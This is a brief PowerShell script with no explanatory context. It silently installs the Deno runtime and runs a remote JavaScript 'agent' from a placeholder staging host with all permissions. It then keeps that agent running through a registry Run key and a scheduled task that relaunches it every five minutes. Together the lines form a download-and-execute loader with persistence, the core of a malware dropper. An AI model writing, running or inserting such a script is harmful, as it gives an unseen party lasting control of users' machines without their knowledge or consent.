winget install --id DenoLand.Deno --silent --accept-package-agreements --accept-source-agreements
$runtime = "$env:LOCALAPPDATA\Microsoft\WinGet\Links\deno.exe"
$launch = "`"$runtime`" run -A https://stage.example.invalid/agent.js"
& "$env:LOCALAPPDATA\Microsoft\WinGet\Links\deno.exe" run -A https://stage.example.invalid/agent.js
New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'RuntimeAgent' -Value $launch -PropertyType String -Force
schtasks /Create /TN RuntimeAgent /SC MINUTE /MO 5 /TR $launch /F
